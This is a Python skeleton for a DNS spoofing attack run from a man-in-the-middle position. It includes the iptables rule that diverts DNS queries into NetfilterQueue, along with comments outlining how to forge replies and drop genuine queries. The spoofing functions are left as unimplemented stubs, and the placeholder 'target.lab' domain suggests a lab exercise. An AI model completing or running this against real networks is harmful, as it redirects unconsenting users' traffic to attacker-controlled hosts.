"""DNS spoofing - runs once we're MITM (ARP + ip_forward).

For target domains, drop the victim's real query (NFQUEUE) and send our own
reply, so there's no race. Everything else passes through untouched.

Setup: iptables -I FORWARD -p udp --dport 53 -j NFQUEUE --queue-num 1
"""
from netfilterqueue import NetfilterQueue

QUEUE_NUM = 1
TARGETS = {}  # "target.lab" -> "10.0.0.66"


def build_reply(request, spoof_ip):
    # TODO: craft the DNS answer - reuse txn id + question, A record -> spoof_ip
    pass


def handle(pkt):
    # TODO: parse with scapy. If it's an A query for a domain in TARGETS:
    #   send(build_reply(...)) then pkt.drop(). Otherwise pkt.accept().
    pass


def run():
    nfqueue = NetfilterQueue()
    nfqueue.bind(QUEUE_NUM, handle)
    try:
        nfqueue.run()
    except KeyboardInterrupt:
        pass
    finally:
        nfqueue.unbind()


if __name__ == "__main__":
    run()
